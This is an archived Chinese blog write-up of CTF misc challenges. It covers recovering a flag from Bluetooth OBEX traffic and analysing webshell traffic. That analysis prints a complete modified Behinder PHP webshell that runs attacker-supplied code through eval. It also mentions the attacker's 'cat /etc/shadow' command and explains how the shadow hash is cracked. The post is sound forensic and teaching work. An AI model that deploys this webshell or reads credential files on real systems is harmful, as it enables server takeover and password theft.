---
title: DASCTF 2025上半年赛 - Misc - WriteUp
author: 2hi5hu
blog_name: 2hi5hu's Blog
blog_url: https://2hi5hu.cn/
source_url: https://2hi5hu.cn/posts/dasctf-2025h1
published_at: '2025-06-22'
archived_at: '2026-12-29'
category: 10-ctf-writeups
tags: []
summary: '[队伍名] - SU [ranking] - 1 碎碎念 临近期末了，很多师傅都去准备期末考，有幸成为队伍的一员来参加这次的dasctf上半年赛季，总的来说这次题目难度还行，最后出了两题misc，不过饶了太多弯路了，其实后面回顾下来是不难的，导致后面没时间写第三题了，后面应该会复现一下的，咱们su也是拿了第一的好名次，...'
license: 版权归原作者所有
content_hash: sha256:4cafafe39f6115bc480ed1e6a76f509f66d2dc77c5b0ef25d2cb8304c8bf0b3c
---

> **原文标题**：DASCTF 2025上半年赛 - Misc - WriteUp
> **作者 / 博客**：2hi5hu（[2hi5hu's Blog](https://2hi5hu.cn/)）
> **原文链接**：<https://2hi5hu.cn/posts/dasctf-2025h1>
> **发布日期**：2025-06-22 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

[队伍名] - SU
[ranking] - 1

![image-20250622001310809](./images/01.webp)

## 碎碎念

临近期末了，很多师傅都去准备期末考，有幸成为队伍的一员来参加这次的dasctf上半年赛季，总的来说这次题目难度还行，最后出了两题misc，不过饶了太多弯路了，其实后面回顾下来是不难的，导致后面没时间写第三题了，后面应该会复现一下的，咱们su也是拿了第一的好名次，也是给我蹭到了qwq（还好没爆零不然拖后腿了）

另外欢迎各位师傅加入我们su哦，详情可以看我的[关于]~

## BlueTrace

### 知识点省流

蓝牙obex协议流量+lsb隐写

### WP

一开始先用neta梭了一下，发现能得到一张jpg，发现显示不全

![img](./images/02.webp)

猜测是neta提取的有问题，估计是做限制了，故转手搓：

众所周知蓝牙传输的协议一般是obex，所以过滤一下，可以发现这里明显是传了一个jpg的

![ed4cdb38-255d-4715-983e-a40cb331f36f](./images/03.webp)

用tshark导出一下

```
tshark -r BlueTrace.pcapng -Y "obex" -T fields -e data > obex_payload.txt
```

导出后将数据拉到010，分析一下会发现藏了一个压缩包（可以直接将流量包拿去binwalk就会发现有这么个压缩包了）

![73797a23-57c2-4259-b7f8-e41edc39ef9c](./images/04.webp)

全部提取出来，根据010的模板会发现内容是不全的

![18ea1d06-c4f1-469b-9805-852254f02093](./images/05.webp)

回到wireshark分析一下，会发现在最后面还漏了一个流量数据，将他单独提取出来拼上后即可修复压缩包

![5c33c1c9-4887-4eb7-9a76-1fe385354b1c](./images/06.webp)

打开后它提示我们密码是蓝牙传输的目标电脑名字

![image-20250622001729675](./images/07.webp)

在wireshark的无线中找到蓝牙设备，然后简单遍历一下就知道密码是`INFERNITYのPC`

![037ef4c1-3084-482d-b309-84d730abda68](./images/08.webp)

解压得到一张奇怪的png图，猜测是lsb隐写，stegsolve分析找到flag

![3face028-403b-4b25-bf82-82785815d9eb](./images/09.webp)

## Webshell Plus

### 知识点省流

魔改冰蝎流量分析+RSA私钥爆破+shadow爆破

### WP

根据题意易得webshell流量，那么就看是哪种常见的，简单分析可以发现传了个shell.php

![f2d163db-1ad0-4da6-b6f0-56d735f686da](./images/10.webp)

其内容如下，不难看出就是冰蝎，但又不太一样，显然魔改了，一开始会进行检测，当攻击者进行密钥交换时（传入gene_key和public_key），shell的key为一个随机的8字节的字符串转hex后取md5的前16个字符，然后用这个key结合传入的public_key进行openssl加密，最后输出被两个8长度的伪造base64字符串包含的base64字符串

```bash
------WebKitFormBoundary2AdFNokm3wx5QuXV
Content-Disposition: form-data; name="file"; filename="shell.php"
Content-Type: text/php

<?php
@error_reporting(0);
session_start();
function geneB64RandStr(int $length): string
{
    $validChars = 'ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789+/';
    $maxIndex = strlen($validChars) - 1;
    $randomString = '';
    for ($i = 0; $i < $length; $i++) {
        $randomString .= $validChars[random_int(0, $maxIndex)];
    }
    return $randomString;
}
if (isset($_POST['gene_key']) and $_POST['public_key']) {
    echo geneB64RandStr(8);
    $public_key = base64_decode($_POST['public_key']);
    $p = bin2hex(random_bytes(8));
    $key = substr(md5($p), 0, 16);
    $_SESSION['k'] = $key;
    if (extension_loaded('openssl')) {
        openssl_public_encrypt($p, $encrypted_key, $public_key, OPENSSL_PKCS1_PADDING);
        echo base64_encode($encrypted_key);
        echo geneB64RandStr(8);
        exit();
    } else {
        die("OpenSSL extension not available");
    }
} else {
    if(!isset($_SESSION['k'])){
        $key = "e45e329feb5d925b"; // Default key: rebeyond
        $_SESSION['k'] = $key;
    }
}
$key = $_SESSION['k'];
 session_write_close();
 $post=file_get_contents("php://input");
 if(!extension_loaded('openssl'))
 {
  $t="base64_"."decode";
  $post=$t($post."");

  for($i=0;$i<strlen($post);$i++) {
        $post[$i] = $post[$i]^$key[$i+1&15];
       }
 }
 else
 {
  $post=openssl_decrypt($post, "AES128", $key);
 }
    $arr=explode('|',$post);
    $func=$arr[0];
    $params=$arr[1];
 class C{public function __invoke($p) {eval($p."");}}
    @call_user_func(new C(),$params);
?>
------WebKitFormBoundary2AdFNokm3wx5QuXV--
```

接着分析，发现攻击者确认传了这俩参数，所以key值就不是默认的了，可以看到回显就是被两个8长度的伪造base64字符串包含的base64字符串，现在要做的就是找到RSA的私钥去解出p值和key

![8d3bdb23-b655-4839-8f02-bfffc63e7014](./images/11.webp)

用厨子解一下传入的public_key，可以得到RSA的公钥，结合搜到的这篇文章

<https://weiyubo.top/2019/03/31/RSA%20%E8%A7%A3%E5%AF%86%20%EF%BC%88%E5%B7%B2%E7%9F%A5%E5%85%AC%E9%92%A5%EF%BC%89/>， 爆破私钥

![1cc33bf5-4e71-4930-be41-74c699ffeed5](./images/12.webp)

用这个在线网站https://www.ssleye.com/ssltool/pub_asysi.html解出n，然后用yafu爆破得到p和q，接着按照文章操作得出私钥文件即可

然后搓个脚本解出p和key

```python
from base64 import b64decode
from Crypto.PublicKey import RSA
from Crypto.Cipher import PKCS1_v1_5

# 将下面两项替换成你实际的数据
encrypted_b64 = "O+le5pAWzAptt0OhVjS5eDX3W3X766Hc8QbKMNflhkZM3t8HArZ8YRFM3G7h7MMYrcASwycx7aSU1OL2tChk3O/O8cjw/0C6Agx5qEDeiI3gtnic5/J+cLB0WcspW2t9OiqteGHBtXZx0cXUjUSU/7tPwfnOS3pXjrJRDisgSwE="
private_key_pem = """-----BEGIN RSA PRIVATE KEY-----
MIICWgIBAAKBgFgmOymT9EJvC8sHTWxov0LQWSomL5DPRiTUEnQnrDmKYGvNSNMJ3V1fR1hr9jQ6
oepvQvjMyWsyTL6J3n9nbOGd5tey/4BLTXHQyaXcSpfl3z61fBJzy91rZrXbzMY1adHH4VYyUoDQ
7qkF2/RVnR8PJVzRoJn+XaH3RabkzHitAgMBAAECgYAb6zfvykmhxPQSQOTXwjFZow2qmN+V2OBZ
h8W0fmBA9T/mxOUc2lH/Yc8CBWe8URm5W7X1gT8GMa825gnPhl1olOcG9QDtvsWZlLa2YIE1VmH9
VexRu+CTaA8YfdQlOQP81P5A8kLOfpqAwvOa166HTTUOLZj1t/wn5DNGDdDnTQJBAJY4ecYJt6OW
6LJsCDoPHDjYPZCtcAv3rAhawzNhltW7Zd5uzN0GqigOWpt+u63pnRXb2HYp2zR5sR/HBbXRqoMC
QQCWOHnGCbejluiybAg6Dxw42D2QrXAL96wIWsMzYZbVu2XebszdBqooDlqbfrut6Z0V29h2Kds0
ebEfxwW10akPAkAomKSYF2IwbIUASt/CSPkYh5/DrIteQJWWQGkGRrZLlnRGM21bwgRUBOUJpqsz
qbGRCbOq407hFI4Ah3mMlFffAkANotDC/kzSJ7e1woK4qnh4XICyKlw6aeAO3hZMCrbDbgBgQZSN
F7bIbg0hgk6NCeC9hDhQ+ZmxWL6QUOOezopXAkAJSa9xZ9Ocse67NBlIaCj4gPuMYs8viR6X6hW0
CXl/c4Aa0+0Cp6NLbD4IPNMseRxK/GNnpl9yCkbSexnQvzMl
-----END RSA PRIVATE KEY-----"""

# 解码Base64后的密文
encrypted_bytes = b64decode(encrypted_b64)

# 导入私钥
rsa_key = RSA.import_key(private_key_pem)
cipher_rsa = PKCS1_v1_5.new(rsa_key)

# 解密
sentinel = b""
decrypted_p = cipher_rsa.decrypt(encrypted_bytes, sentinel)

# 输出结果
print("[+] Recovered p (hex):", decrypted_p)
print("[+] Derived AES key (md5(p)[:16]):", __import__("hashlib").md5(decrypted_p).hexdigest()[:16])

# [+] Recovered p (hex): b'519a73ca97a9e3ea'
# [+] Derived AES key (md5(p)[:16]): d14d8ce94563e71a
```

得到key就可以对流量解密了

用在线网站

<http://tools.bugscaner.com/cryptoaes/>解密

得在tcp流（注意必须得是追踪tcp，http流中的数据有缺失）32中找到cat /etc/shadow部分的回显，然后base64解一下msg，最后爆破shadow的hash即可得到密码

![10d2a55b-44db-4c81-bd2a-adbec616f8e3](./images/13.webp)

![f25eb3cf-056f-4b30-b231-9dc4ed376269](./images/14.webp)

![5e5cb79a-8085-4868-85b6-fdbad412cce9](./images/15.webp)

md5之后套上flag格式即可

## 一把嗦（复现）

### 知识点省流

### WP
